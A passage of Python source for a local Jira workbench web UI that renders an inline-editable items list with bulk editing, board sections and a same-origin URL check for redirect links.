    component_options: list[str],
    assignee_options: list[str],
    fix_version_groups_union: list[tuple[str, list[str]]],
    return_to_url: str,
    show_revert: bool = False,
) -> str:
    def options_html(values: list[str], *, placeholder: str = "(choose)") -> str:
        return f'<option value="">{placeholder}</option>' + "".join(
            f'<option value="{html.escape(value)}">{html.escape(value) or "(none)"}</option>' for value in values if value
        )

    def multi_options_html(groups: list[tuple[str, list[str]]] | None, flat: list[str] | None = None) -> str:
        if groups is not None:
            return "".join(
                f'<optgroup label="{html.escape(label)}">'
                + "".join(f'<option value="{html.escape(value)}">{html.escape(value)}</option>' for value in values)
                + "</optgroup>"
                for label, values in groups
                if values
            )
        return "".join(f'<option value="{html.escape(value)}">{html.escape(value)}</option>' for value in flat or [])

    done_json = html.escape(json.dumps(done_statuses), quote=True)
    # formaction routes just this one button's submit to a different
    # endpoint than the form's own default action (bulk-fields) -- same
    # shared `keys` checkboxes and `return_to`, no second form needed.
    # Only offered on the Modified Items board (see MODIFIED_BOARD_NAME):
    # that's the one place a bulk selection is specifically "these are all
    # locally modified", where "discard the lot" is a sensible one-click
    # action -- elsewhere a selection is a mix of editable rows in general.
    revert_button_html = (
        '<button type="submit" formaction="/items/bulk-revert" class="btn btn-danger" '
        'onclick="return jiraWbBulkRevertConfirm()" '
        'title="Discard all local unpushed changes for every selected item">Revert</button>'
        if show_revert
        else ""
    )
    return f"""
    <form id="{BULK_EDIT_FORM_ID}" method="post" action="/items/bulk-fields" class="bulk-edit-bar">
      <input type="hidden" name="return_to" value="{html.escape(return_to_url)}">
      <span id="bulk-select-count">0 selected</span>

      <select name="bulk_field" id="bulk-field-select" onchange="jiraWbBulkFieldChanged(this)">
        <option value="status">Status</option>
        <option value="priority">Priority</option>
        <option value="component">Component</option>
        <option value="assignee">Assignee</option>
        <option value="fixVersions">Fix version</option>
      </select>

      <span class="bulk-edit-value" data-bulk-field="status">
        <select name="status_value" data-done="{done_json}" onchange="jiraWbBulkStatusChanged(this)">
          {options_html(status_options)}
        </select>
        <select name="resolution" id="bulk-resolution-select" style="display: none;">
          {options_html(resolution_options, placeholder="Resolution…")}
        </select>
      </span>

      <span class="bulk-edit-value" data-bulk-field="priority" style="display: none;">
        <select name="priority_value">{options_html(priority_options)}</select>
      </span>

      <span class="bulk-edit-value" data-bulk-field="component" style="display: none;">
        <select name="component_value" multiple size="4">{multi_options_html(None, component_options)}</select>
      </span>

      <span class="bulk-edit-value" data-bulk-field="assignee" style="display: none;">
        <select name="assignee_value">{options_html(["(unassigned)", *assignee_options])}</select>
      </span>

      <span class="bulk-edit-value" data-bulk-field="fixVersions" style="display: none;">
        <select name="fixversions_value" multiple size="4">{multi_options_html(fix_version_groups_union)}</select>
      </span>

      <button type="submit" onclick="return jiraWbBulkConfirm()">Apply</button>
      {revert_button_html}
    </form>
    """


# jiraWbBulkConfirm reads the live checked count and the field dropdown's
# current selection at click time (not values baked in at render time)
# since a page reload is the only thing that ever changes what's checked
# -- no separate state to keep in sync beyond the one visible counter span.
BULK_EDIT_SCRIPT = """
<script>
function jiraWbBulkSelectedCount() {
  return document.querySelectorAll('.bulk-row-checkbox:checked').length;
}
function jiraWbBulkUpdateCount() {
  var count = jiraWbBulkSelectedCount();
  var el = document.getElementById('bulk-select-count');
  if (el) el.textContent = count + ' selected';
  var all = document.querySelectorAll('.bulk-row-checkbox');
  var checked = document.querySelectorAll('.bulk-row-checkbox:checked');
  var selectAll = document.getElementById('bulk-select-all');
  if (selectAll) selectAll.checked = all.length > 0 && checked.length === all.length;
  var bar = document.getElementById('bulk-edit-form');
  if (bar) bar.classList.toggle('bulk-edit-bar-visible', count > 0);
}
function jiraWbBulkToggleAll(headerCheckbox) {
  document.querySelectorAll('.bulk-row-checkbox').forEach(function (cb) { cb.checked = headerCheckbox.checked; });
  jiraWbBulkUpdateCount();
}
function jiraWbBulkFieldChanged(select) {
  document.querySelectorAll('.bulk-edit-value').forEach(function (el) {
    el.style.display = el.dataset.bulkField === select.value ? '' : 'none';
  });
}
function jiraWbBulkConfirm() {
  var count = jiraWbBulkSelectedCount();
  if (count === 0) {
    alert('Select at least one item first.');
    return false;
  }
  var fieldSelect = document.getElementById('bulk-field-select');
  var fieldLabel = fieldSelect.options[fieldSelect.selectedIndex].text;
  return confirm(
    'Set ' + fieldLabel + ' on ' + count + ' selected item(s)?\\n\\n' +
    'This stages a local edit for each -- nothing is pushed to Jira until you review and push it separately.'
  );
}
function jiraWbBulkRevertConfirm() {
  var count = jiraWbBulkSelectedCount();
  if (count === 0) {
    alert('Select at least one item first.');
    return false;
  }
  return confirm(
    'Discard all local unpushed changes for ' + count + ' selected item(s)?\\n\\n' +
    'This cannot be undone.'
  );
}
function jiraWbBulkStatusChanged(select) {
  var done = JSON.parse(select.dataset.done || '[]');
  var resolutionSelect = document.getElementById('bulk-resolution-select');
  if (resolutionSelect) resolutionSelect.style.display = done.indexOf(select.value) !== -1 ? '' : 'none';
}
</script>
"""


def _local_href(value: str | None) -> str | None:
    """Return ``value`` when it is safe to render as a same-origin link.

    Request-supplied URLs (``flash_href``, ``return_to``) end up in
    ``href`` attributes; HTML escaping keeps the attribute intact but does
    nothing about the URL's scheme, so ``javascript:``/``data:`` links
    would run in the workbench origin on click. Only a local absolute path
    is accepted: one leading "/" not followed by "/" or "\\" (browsers
    treat both as protocol-relative), and no whitespace, control
    characters, or backslashes anywhere (browsers strip tabs/newlines and
    fold "\\" into "/" before parsing, which could turn "/\\t/evil" into
    "//evil"). Anything else yields None.
    """
    if not value or not value.startswith("/"):
        return None
    if len(value) > 1 and value[1] in "/\\":
        return None
    if any(ch <= " " or ch == "\x7f" or ch == "\\" for ch in value):
        return None
    return value


class _ItemRowRenderer:
    """Builds the Items list's inline-editable row cells for any set of
    manifest items -- shared by the Items list itself and the Detail page's
    Children grid, so both offer the exact same per-row editors.

    Every per-field option list (and read-only status, and status'
    done-category classification) is per-project, not per-row -- fetched
    once per distinct project actually *rendered* (not the full unfiltered
    dataset -- see project_scoped_items_for), and cached for any repeat
    project across the visible rows."""

    # The Items list's own column order -- the Children grid reuses it
    # verbatim (minus the bulk-select checkbox column) so both tables read
    # the same way.
    COLUMN_LABELS = ("", "Key", "Status", "Component", "Summary", "Pr", "Assignee", "Fix version")
    COLGROUP_WIDTHS = ("36px", "90px", "130px", "130px", "", "44px", "48px", "170px")

    def __init__(self, jira_dir: Path, config: WorkbenchConfig, return_to_url: str) -> None:
        self.jira_dir = jira_dir
        self.config = config
        # Resolution names aren't project-scoped (Jira's Resolution field is
        # instance-wide, not per-project workflow config, unlike status/
        # priority) and aren't part of the manifest-item enrichment
        # _project_scoped_options relies on -- computed once here (not once
        # per row) straight from the observed_field_options local-scan the
        # same way status_categories above already is.
        # A leading "" entry (rendered as "(none)" by
        # _pill_select_options_template_html's own empty-label fallback) lets
        # a status transition to Done submit with no resolution, or clear one
        # already set -- the Detail page's own _status_pill_form_html carries
        # the same leading "" convention.
        self.resolution_options = ["", *observed_field_options(jira_dir, "resolution")]
        # The row-widget forms all POST to /items/{key}/fields or /status,
        # whose success/error path defaults to redirecting back to the single-
        # item Detail page -- an edit made from a row here instead needs to
        # land back on the page that rendered it (the same list view with its
        # filters/sort/swimlane, or the parent's Detail page for a Children
        # grid), so every row form carries that URL along as a hidden
        # "return_to" field for the route to redirect back to instead.
        self.return_to_url = return_to_url
        self.extra_hidden = f'<input type="hidden" name="return_to" value="{html.escape(return_to_url)}">'
        # Which rows have a local shadow (an edit staged but not yet pushed)
        # -- a cheap directory glob (modified_issue_keys), computed once here
        # rather than once per row.
        self.modified_keys = modified_issue_keys(jira_dir)
        self._options_cache: dict[tuple[str, str], list[str]] = {}
        self._version_groups_cache: dict[str, list[tuple[str, list[str]]]] = {}
        self._done_statuses_cache: dict[str, list[str]] = {}
        self._read_only_cache: dict[str, bool] = {}
        self._component_field_cache: dict[str, str | None] = {}
        self._project_items_cache: dict[str, list[dict[str, Any]]] = {}
        # Every pill-select's option list (Type/Priority/Status/Component/
        # Assignee/Fix Version -- all six editable fields share this one
        # widget, see _pill_select_row_trigger_html) is identical for every
        # row sharing the same field+project -- registered into a shared
        # <template> (see _pill_select_options_template_html) the first time
        # a given key is needed, emitted once at the bottom of the page (see
        # templates_html), and cloned into each row's own menu lazily on
        # first open (jiraWbPillPopulate) instead of every row shipping its
        # own full copy regardless of whether it's ever opened. This is the
        # fix for the Items list's actual page-weight problem: on a real
        # dataset these fields' repeated option markup was measured at the
        # large majority of each row's own HTML.
        self._pill_templates_by_key: dict[str, str] = {}
        self._pill_templates_html: list[str] = []
        self.any_editable = False

    def ensure_pill_template(
        self,
        key: str,
        options: list[str],
        icon_map: dict[str, tuple[str, str]] | None = None,
        default_icon: tuple[str, str] | None = None,
        *,
        empty_icon_html: str | None = None,
        icon_renderer: Callable[[str], str] | None = None,
        single: bool = True,
        groups: list[tuple[str, list[str]]] | None = None,
        label_map: dict[str, str] | None = None,
    ) -> str:
        if key not in self._pill_templates_by_key:
            template_id = f"t{len(self._pill_templates_by_key)}"
            self._pill_templates_by_key[key] = template_id
            self._pill_templates_html.append(
                _pill_select_options_template_html(
                    template_id,
                    options,
                    icon_map=icon_map,
                    default_icon=default_icon,
                    empty_icon_html=empty_icon_html,
                    icon_renderer=icon_renderer,
                    single=single,
                    groups=groups,
                    label_map=label_map,
                )
            )
        return self._pill_templates_by_key[key]

    def templates_html(self) -> str:
        return "".join(self._pill_templates_html)

    def component_field_for(self, project: str) -> str | None:
        if project not in self._component_field_cache:
            self._component_field_cache[project] = self.config.effective_component_field(project)
        return self._component_field_cache[project]

    def project_scoped_items_for(self, project: str) -> list[dict[str, Any]]:
        # A project-scoped SQL fetch (see filtered_manifest_items) instead
        # of grouping the full unfiltered dataset in Python -- offers every
        # option that project's synced issues actually have, just without
        # ever materializing the other projects' items to get there.
        if project not in self._project_items_cache:
            self._project_items_cache[project] = filtered_manifest_items(
                self.jira_dir, self.component_field_for(project), field_filters={"project": [project]}
            )
        return self._project_items_cache[project]

    def type_options_for(self, project: str) -> list[str]:
        key = ("type", project)
        if key not in self._options_cache:
            self._options_cache[key] = _project_scoped_options(self.project_scoped_items_for(project), "type")
        return self._options_cache[key]

    def priority_options_for(self, project: str) -> list[str]:
        key = ("priority", project)
        if key not in self._options_cache:
            self._options_cache[key] = _project_scoped_priority_options(self.project_scoped_items_for(project))
        return self._options_cache[key]

    def status_options_for(self, project: str) -> list[str]:
        key = ("status", project)
        if key not in self._options_cache:
            self._options_cache[key] = _project_scoped_options(self.project_scoped_items_for(project), "status")
        return self._options_cache[key]

    def done_statuses_for(self, project: str) -> list[str]:
        if project not in self._done_statuses_cache:
            categories = observed_status_category_map(self.jira_dir, project)
            self._done_statuses_cache[project] = [
                status for status in self.status_options_for(project) if categories.get(status) == "done"
            ]
        return self._done_statuses_cache[project]

    def assignee_options_for(self, project: str) -> list[str]:
        key = ("assignee", project)
        if key not in self._options_cache:
            self._options_cache[key] = [
                "(unassigned)",
                *_active_assignee_options(self.jira_dir, self.config, project, self.project_scoped_items_for(project)),
            ]
        return self._options_cache[key]

    def component_options_for(self, project: str) -> list[str]:
        key = ("component", project)
        if key not in self._options_cache:
            self._options_cache[key] = _active_component_options(
                self.jira_dir, project, self.component_field_for(project), self.project_scoped_items_for(project)
            )
        return self._options_cache[key]

    def fix_version_groups_for(self, project: str) -> list[tuple[str, list[str]]]:
        if project not in self._version_groups_cache:
            observed = {
                version
                for scoped_item in self.project_scoped_items_for(project)
                for version in (scoped_item.get("fixVersions") or [])
            }
            self._version_groups_cache[project] = fix_version_groups(self.jira_dir, project, observed)
        return self._version_groups_cache[project]

    def component_template_options_for(self, project: str) -> list[str]:
        key = ("componentTemplate", project)
        if key not in self._options_cache:
            # A project with no dedicated component_field uses Jira's native
            # (genuinely multi-valued) "components" field, comma-joined into
            # one display string per item (e.g. "Cloud, Spark") -- splitting
            # is required here so each individual component ends up as its
            # own observed option, not one unmatchable combined string that
            # would never equal any single template option's value.
            observed: set[str] = set()
            for scoped_item in self.project_scoped_items_for(project):
                observed.update(comma_parts(str(scoped_item.get("component") or "")))
            observed.discard("_unassigned")
            # An item can still carry an archived component as its own
            # current value, and a plain "not in the official list" fallback
            # used to reinstate exactly that into the dropdown, since an
            # archived component is deliberately missing from
            # component_options_for's own official list too.
            official = self.component_options_for(project)
            archived = archived_component_names(self.jira_dir, project)
            known_lower = {value.strip().lower() for value in official}
            extra = sorted(
                value for value in observed if value.strip().lower() not in known_lower and value.strip().lower() not in archived
            )
            self._options_cache[key] = [*official, *extra]
        return self._options_cache[key]

    def project_is_read_only(self, project: str) -> bool:
        return self._read_only_cache.setdefault(project, is_project_read_only(self.jira_dir, project))

    def is_editable(self, item: dict[str, Any]) -> bool:
        # Non-Jira rows (e.g. a Freshdesk ticket, tagged item["source"] !=
        # "jira" by all_items) are always read-only in this pass -- no
        # shadow/push pipeline exists for them yet, same reasoning as a
        # read-only Jira project, just source-wide instead of
        # project-scoped. See the "Freshdesk as a second source" plan.
        project = str(item.get("project") or "")
        return bool(project) and item.get("source", "jira") == "jira" and not self.project_is_read_only(project)

    def field_cells_html(self, item: dict[str, Any]) -> str:
        """Every <td> of one row except the leading bulk-select checkbox,
        in COLUMN_LABELS order."""
        key = html.escape(str(item.get("key", "")))
        project = str(item.get("project") or "")
        item_type = str(item.get("type") or "")
        item_priority = str(item.get("priority") or "")
        extra_hidden = self.extra_hidden
        if self.is_editable(item):
            self.any_editable = True
            action = f"/items/{key}/fields"
            type_cell = _pill_select_row_trigger_html(
                action,
                "type",
                [item_type],
                self.ensure_pill_template(
                    f"type::{project}", self.type_options_for(project), TYPE_ICONS_SVG, DEFAULT_TYPE_ICON_SVG
                ),
                single=True,
                pill_icon_html=lambda v: _icon_span(v, TYPE_ICONS_SVG, DEFAULT_TYPE_ICON_SVG),
                extra_hidden=extra_hidden,
                compact=True,
            )
            priority_cell = _pill_select_row_trigger_html(
                action,
                "priority",
                [item_priority],
                self.ensure_pill_template(
                    f"priority::{project}",
                    self.priority_options_for(project),
                    PRIORITY_ICONS_SVG,
                    DEFAULT_TYPE_ICON_SVG,
                    empty_icon_html=NO_PRIORITY_ICON_HTML,
                ),
                single=True,
                pill_icon_html=lambda v: _icon_span(v, PRIORITY_ICONS_SVG, DEFAULT_TYPE_ICON_SVG),
                extra_hidden=extra_hidden,
                compact=True,
            )
            status_cell = _status_pill_widget_html(
                f"/items/{key}/status",
                self.ensure_pill_template(f"status::{project}", self.status_options_for(project)),
                str(item.get("status") or ""),
                self.done_statuses_for(project),
                self.ensure_pill_template("resolution", self.resolution_options),
                extra_hidden=extra_hidden,
            )
            # "_unassigned" is sync.py's real on-disk sentinel for "no
            # component" on the item dict itself, not just a display
            # artifact -- must never leak into an editor as if it were a
            # real component name (matching the filter checkbox's own
            # "(unassigned)" convention elsewhere on the Items list).
            raw_component = str(item.get("component") or "")
            current_component = "" if raw_component == "_unassigned" else raw_component
            component_field = self.component_field_for(project)
            component_single = bool(component_field)
            component_current = [current_component] if component_single else comma_parts(current_component)
            component_cell = _pill_select_row_trigger_html(
                action,
                component_field or "components",
                component_current,
                self.ensure_pill_template(
                    f"component::{project}", self.component_template_options_for(project), single=component_single
                ),
                single=component_single,
                extra_hidden=extra_hidden,
            )
            assignee_name = str(item.get("assignee") or "") or "(unassigned)"
            assignee_cell = _pill_select_row_trigger_html(
                action,
                "assignee",
                [assignee_name],
                # The shared template can't show *this* row's real avatar
                # photo for every other row's own current assignee too --
                # it always renders initials-only (_avatar_span with no
                # photo_url); the pill below (per-row, always rendered)
                # still shows the real photo for the actual current one.
                # Roster only (project Access members minus
                # exclude_assignees) -- NOT unioned with every name observed
                # on synced issues, which re-added ex-members to every row's
                # menu. A row whose current assignee is off the roster still
                # shows that person in its own pill; they just aren't
                # offered as a choice.
                self.ensure_pill_template(
                    f"assignee::{project}",
                    self.assignee_options_for(project),
                    icon_renderer=lambda value: _avatar_span(value, ""),
                ),
                single=True,
                pill_icon_html=lambda v: _avatar_span(v, str(item.get("assigneeAvatarUrl") or "")),
                extra_hidden=extra_hidden,
                compact=True,
            )
            fix_version_single = self.config.fix_version_single_select_project(project)
            fix_version_current = list(item.get("fixVersions") or [])
            if fix_version_single:
                fix_version_current = fix_version_current[:1]
            fix_version_project_groups = self.fix_version_groups_for(project)
            fix_version_cell = _pill_select_row_trigger_html(
                action,
                "fixVersions",
                fix_version_current,
                self.ensure_pill_template(
                    f"fixVersion::{project}",
                    [name for _, names in fix_version_project_groups for name in names],
                    single=fix_version_single,
                    groups=fix_version_project_groups,
                ),
                single=fix_version_single,
                extra_hidden=extra_hidden,
            )
            summary_cell = _text_editor_html(
                action, "summary", str(item.get("summary") or ""), extra_hidden=extra_hidden, preserve_list_scroll=True
            )
        else:
            type_cell = _type_icon_cell(item_type)
            priority_cell = _priority_icon_cell(item_priority)
            status_cell = html.escape(str(item.get("status", "")))
            component_cell = html.escape(display_component(item.get("component")))
            assignee_name = str(item.get("assignee") or "")
            assignee_cell = _avatar_span(assignee_name, str(item.get("assigneeAvatarUrl") or ""))
            fix_version_cell = html.escape(str(item.get("fixVersion", "")))
            summary_cell = html.escape(str(item.get("summary", "")))
        modified_badge_html = (
            ' <span class="modified-badge" title="Locally edited, not yet pushed to Jira">●</span>'
            if str(item.get("key") or "") in self.modified_keys
            else ""
        )
        return (
            f'<td class="pill-select-cell">{type_cell}</td>'
            f'<td><a href="/items/{key}">{key}</a>{modified_badge_html}</td>'
            f'<td class="pill-select-row-cell">{status_cell}</td>'
            f'<td class="pill-select-row-cell">{component_cell}</td>'
            f'<td class="row-field-cell">{summary_cell}</td>'
            f'<td class="pill-select-cell">{priority_cell}</td>'
            f'<td class="pill-select-cell">{assignee_cell}</td>'
            f'<td class="pill-select-row-cell">{fix_version_cell}</td>'
        )

    @classmethod
    def colgroup_html(cls, *, leading: tuple[str, ...] = (), trailing: tuple[str, ...] = ()) -> str:
        cols = "".join(
            f'<col style="width: {width};">' if width else "<col>"
            for width in (*leading, *cls.COLGROUP_WIDTHS, *trailing)
        )
        return f"<colgroup>{cols}</colgroup>"


_BOARD_SCOPE_LABELS = {"active": "Active", "backlog": "Backlog"}


def _board_scope_cell_html(renderer: _ItemRowRenderer, item: dict[str, Any], board: str, scope: str) -> str:
    """One Items-list row's Scope pill for the selected board. Choosing the
    other value posts to /items/{key}/board-scope, which moves the issue in
    Jira right away (like dragging between sections), not a staged edit."""
    label = _BOARD_SCOPE_LABELS.get(scope, scope)
    if not renderer.is_editable(item):
        return html.escape(label)
    key = html.escape(str(item.get("key", "")))
    project = str(item.get("project") or "")
    hidden = (
        f'<input type="hidden" name="project" value="{html.escape(project)}">'
        f'<input type="hidden" name="board" value="{html.escape(board)}">'
        f"{renderer.extra_hidden}"
    )
    return _pill_select_row_trigger_html(
        f"/items/{key}/board-scope",
        None,
        [scope],
        renderer.ensure_pill_template("boardScope", list(_BOARD_SCOPE_LABELS), label_map=_BOARD_SCOPE_LABELS),
        single=True,
        pill_label=lambda value: _BOARD_SCOPE_LABELS.get(value, value),
        value_field_name="target_scope",
        on_select="jiraWbScopeSelected",
        extra_hidden=hidden,
    )


def render_items_page(
    items: list[dict[str, Any]],
    total: int,
    query: dict[str, Any],
    boards: list[str],
    allowed_version_names: set[str],
    jira_dir: Path,
    config: WorkbenchConfig,
    *,
    flash: str | None = None,
    flash_kind: str | None = None,
    flash_href: str | None = None,
) -> str:
    # query["sort"] already holds the resolved item-dict field name (see
    # _sort_header, which is the only place that sets it) -- not the
    # display label, so this looks it up by value, never by key. Falls
    # back to "key" (not left unsorted) when no column has been explicitly
    # clicked, so the default view shows the most recently created issues
    # first (Jira keys increment over time) instead of arbitrary manifest
    # order -- combined with "dir" defaulting to "desc" everywhere else on
    # this page, that's latest-first out of the box.
    sort_field = query.get("sort") or "key"
    board_value = query.get("board") or ""
    # The synthetic "Modified Items" board (see MODIFIED_BOARD_NAME) has no
    # real Active/Backlog split and no meaningful grouping axis -- always a
    # flat list, regardless of whatever swimlane happens to still be
    # selected from a previous board.
    swimlane_mode = "none" if board_value == MODIFIED_BOARD_NAME else normalize_swimlane(query.get("swimlane"))
    items = sort_items_for_swimlane(items, swimlane_mode, sort_field=sort_field, reverse=query.get("dir") != "asc")

    # Row cells (and every per-project option list behind their inline
    # editors) come from _ItemRowRenderer, shared with the Detail page's
    # Children grid. Every row form carries this exact list URL (filters/
    # sort/swimlane) as return_to, so an inline edit lands back here.
    return_to_url = f"/?{urlencode(query, doseq=True)}"
    row_renderer = _ItemRowRenderer(jira_dir, config, return_to_url)
    modified_keys = row_renderer.modified_keys

    # When a specific board is selected with no explicit scope filter (and
    # no swimlane grouping active), the flat list becomes two collapsible
    # sections -- Active and Backlog -- matching Jira's own backlog view,
    # ordered by that board's real rank order (cached backlogKeys/
    # boardKeys, refreshed by `jira-wb meta refresh --boards`, extended
    # with a "boardKeys" -- the active-side rank order -- alongside the
    # pre-existing "backlogKeys") rather than whatever sort/filter order
    # this page would otherwise use. Deliberately doesn't combine with
    # swimlane grouping -- picking a swimlane already means "I want that
    # grouping instead", not stacked on top of this one.
    # Only a cached Jira board (kind "jira", with an id) qualifies: drops
    # and scoped creation move issues through Jira's board API, which a
    # locally-defined board has no counterpart in.
    board_scope_value = query.get("board_scope") or ""
    board_entry = None
    if board_value and board_value != MODIFIED_BOARD_NAME and not board_scope_value and swimlane_mode == "none":
        board_entry = next(
            (
                b
                for b in load_cached_boards(jira_dir)
                if str(b.get("name") or "") == board_value and b.get("kind") == "jira" and b.get("id") is not None
            ),
            None,
        )
    sections_mode = board_entry is not None
    section_order: dict[str, list[str]] = {"active": [], "backlog": []}
    if board_entry is not None:
        section_order["backlog"] = [k for k in (board_entry.get("backlogKeys") or []) if isinstance(k, str)]
        section_order["active"] = [k for k in (board_entry.get("boardKeys") or []) if isinstance(k, str)]

    def item_scope(item: dict[str, Any]) -> str:
        # "backlog" only if this board's cache actually says so -- an item
        # with no boardStatus entry at all for this board (e.g. never
        # classified, or the board refresh predates it) defaults to
        # "active" instead of silently disappearing from both sections.
        return str(item.get("boardStatus", {}).get(board_value) or "active")

    if sections_mode:

        def rank_index(item: dict[str, Any]) -> int:
            order_list = section_order.get(item_scope(item)) or []
            try:
                return order_list.index(str(item.get("key") or ""))
            except ValueError:
                return len(order_list)

        # Active first, matching Jira's own backlog view layout (board/
        # sprint section above, backlog below). sorted() is stable, so
        # items missing from the cached order (e.g. very recently moved or
        # created, before the next board refresh) keep their existing
        # relative order, appended after ranked ones rather than jumping
        # around unpredictably.
        items = sorted(items, key=lambda item: (0 if item_scope(item) == "active" else 1, rank_index(item)))

    rows = []
    any_editable = False
    # Every project that actually rendered at least one editable row -- the
    # bulk-edit bar's own option lists (built once, after the loop) are the
    # union of these projects' own per-project option closures above,
    # exactly the values any one of the selected rows could actually use.
    bulk_projects: set[str] = set()
    lane_seen: object = object()  # sentinel guaranteed to differ from any real lane label
    current_lane = lane_seen
    section_seen: object = object()
    current_section = section_seen
    new_issue_base_params: dict[str, str] = {"return_to": return_to_url}
    selected_projects_for_create = [value for value in query.get("project", []) if value]
    if len(selected_projects_for_create) == 1:
        new_issue_base_params["project"] = selected_projects_for_create[0]
    # Keep scope controls available in filtered board views too, so an issue
    # can move out of Active or Backlog without first clearing the filter.
    show_scope_column = bool(board_value) and board_value != MODIFIED_BOARD_NAME
    column_count = 1 + len(_ItemRowRenderer.COLUMN_LABELS) + (1 if show_scope_column else 0)
    # Sub-tasks always sit directly under their parent, regardless of sort,
    # swimlane, or board section -- applied last, over the final order. A
    # grouped sub-task takes its parent's lane/section (group_item below),
    # so it never opens a stray header of its own mid-group.
    for item, grouped_parent in group_subtasks_under_parents(items):
        group_item = grouped_parent or item
        if swimlane_mode != "none":
            lane = swimlane_label(group_item, swimlane_mode) or ""
            if lane != current_lane:
                current_lane = lane
                rows.append(
                    f'<tr class="swimlane-header" data-lane="{html.escape(lane)}" '
                    'onclick="jiraWbToggleSwimlane(this)">'
                    f'<td colspan="{column_count}">{html.escape(lane)}</td></tr>'
                )
        if sections_mode:
            section = item_scope(group_item)
            if section != current_section:
                current_section = section
                label = "Active" if section == "active" else "Backlog"
                section_new_issue_href = (
                    f"/items/new?{urlencode({**new_issue_base_params, 'board': board_value, 'target_scope': section})}"
                )
                rows.append(
                    f'<tr class="swimlane-header section-header" data-scope="{section}" '
                    'onclick="jiraWbToggleSection(this)" ondragover="jiraWbDragOver(event)" ondrop="jiraWbDrop(event)">'
                    f'<td colspan="{column_count}">{label} '
                    f'<a href="{section_new_issue_href}" class="new-issue-fab-small" '
                    f'title="Create a new Jira issue in {label}" onclick="event.stopPropagation()">+</a>'
                    "</td></tr>"
                )
        key = html.escape(str(item.get("key", "")))
        project = str(item.get("project") or "")
        if row_renderer.is_editable(item):
            any_editable = True
            bulk_projects.add(project)
            bulk_checkbox_cell = (
                f'<td><input type="checkbox" name="keys" value="{key}" form="{BULK_EDIT_FORM_ID}" '
                f'class="bulk-row-checkbox" onchange="jiraWbBulkUpdateCount()"></td>'
            )
        else:
            # No bulk-select checkbox either -- a read-only project's rows
            # can never actually be bulk-edited (post_bulk_fields skips
            # them the same way single-row edits already are blocked here),
            # so offering one would just be a checkbox that does nothing.
            bulk_checkbox_cell = "<td></td>"
        # A grouped sub-task moves with its parent, so it isn't itself a
        # drag source for board re-ranking.
        row_drag_attrs = (
            f' data-scope="{item_scope(item)}" data-key="{key}" data-project="{html.escape(project)}" '
            'draggable="true" ondragstart="jiraWbDragStart(event)" '
            'ondragover="jiraWbDragOver(event)" ondrop="jiraWbDrop(event)"'
            if sections_mode and grouped_parent is None
            else ""
        )
        row_class = ' class="subtask-row"' if grouped_parent is not None else ""
        scope_cell = ""
        if show_scope_column:
            scope_cell = f'<td class="pill-select-row-cell">{_board_scope_cell_html(row_renderer, item, board_value, item_scope(item))}</td>'
        rows.append(
            f"<tr{row_class}{row_drag_attrs}>{bulk_checkbox_cell}"
            f"{row_renderer.field_cells_html(item)}{scope_cell}</tr>"
        )
    # Only a real "select all" control when at least one row actually has
    # its own bulk-select checkbox -- an empty header cell (matching every
    # read-only row's own empty placeholder) otherwise, same reasoning as
    # pill_select_script's own any_editable gate below.
    select_all_header = (
        '<th><input type="checkbox" id="bulk-select-all" onclick="jiraWbBulkToggleAll(this)" '
        'title="Select/deselect every row on this page"></th>'
        if any_editable
        else "<th></th>"
    )
    headers = select_all_header + "".join(
        _sort_header(label, query) for label in _ItemRowRenderer.COLUMN_LABELS
    )
    if show_scope_column:
        headers += "<th>Scope</th>"
    # return_to round-trips back through the New Issue form (a hidden
    # field there, same idea as the row-widgets' own return_to above) so
    # a created issue lands back on this exact list view, not the Detail
    # page -- see post_new_issue. In sections_mode, the two per-section "+"
    # buttons (built in the row loop above) already cover creation with an
    # unambiguous target scope, so this generic bottom FAB -- which has no
    # scope to hand off -- is suppressed rather than offering a third,
    # scope-less way to create that would reintroduce the exact ambiguity
    # this feature exists to remove.
    bottom_fab_html = ""
    if not sections_mode:
        new_issue_href = f"/items/new?{urlencode(new_issue_base_params)}"
        bottom_fab_html = f'<p><a href="{new_issue_href}" class="new-issue-fab" title="Create a new Jira issue">+</a></p>'
    pill_select_script = PILL_SELECT_SCRIPT + STATUS_PILL_SCRIPT if any_editable else ""
    if any_editable and show_scope_column:
        pill_select_script += BOARD_SCOPE_SCRIPT
    swimlane_script = SWIMLANE_TOGGLE_SCRIPT if swimlane_mode != "none" else ""
    board_sections_script = BOARD_SECTIONS_SCRIPT if sections_mode else ""
    bulk_edit_bar_html = ""
    bulk_edit_script = ""
    if any_editable:
        # Union across every project that actually rendered an editable
        # row -- the same per-project option closures each row's own
        # widget already calls above, just merged across projects instead
        # of scoped to one, since a bulk selection can span several.
        bulk_status: set[str] = set()
        bulk_done: set[str] = set()
        bulk_priority: set[str] = set()
        bulk_component: set[str] = set()
        bulk_assignee: set[str] = set()
        bulk_released: set[str] = set()
        bulk_unreleased: set[str] = set()
        for bulk_project in bulk_projects:
            bulk_status.update(row_renderer.status_options_for(bulk_project))
            bulk_done.update(row_renderer.done_statuses_for(bulk_project))
            bulk_priority.update(row_renderer.priority_options_for(bulk_project))
            bulk_component.update(row_renderer.component_template_options_for(bulk_project))
            bulk_assignee.update(
                value for value in row_renderer.assignee_options_for(bulk_project) if value != "(unassigned)"
            )
            for group_label, group_values in row_renderer.fix_version_groups_for(bulk_project):
                (bulk_released if group_label == "Released" else bulk_unreleased).update(group_values)
        bulk_fix_version_groups: list[tuple[str, list[str]]] = []
        if bulk_released:
            bulk_fix_version_groups.append(("Released", sorted(bulk_released)))
        if bulk_unreleased:
            bulk_fix_version_groups.append(("Unreleased", sorted(bulk_unreleased)))
        bulk_edit_bar_html = _bulk_edit_bar_html(
            status_options=sorted(bulk_status),
            done_statuses=sorted(bulk_done),
            resolution_options=row_renderer.resolution_options,
            priority_options=sorted(bulk_priority, key=lambda name: PRIORITY_RANK.get(name.strip().lower(), len(PRIORITY_RANK))),
            component_options=sorted(bulk_component),
            assignee_options=sorted(bulk_assignee),
            fix_version_groups_union=bulk_fix_version_groups,
            return_to_url=return_to_url,
            show_revert=board_value == MODIFIED_BOARD_NAME,
        )
        bulk_edit_script = BULK_EDIT_SCRIPT
    flash_banner = ""
    if flash:
        kind = flash_kind or "success"
        message_html = html.escape(flash)
        safe_flash_href = _local_href(flash_href)
        if safe_flash_href:
            message_html = f'<a href="{html.escape(safe_flash_href)}">{message_html}</a>'
        flash_banner = f'<p class="flash flash-{html.escape(kind)}">{message_html}</p>'
    # Counts every locally modified issue, not just whatever's currently
    # filtered/visible -- "is there anything anywhere that needs pushing"
    # rather than a count tied to today's filter. Links to a review page
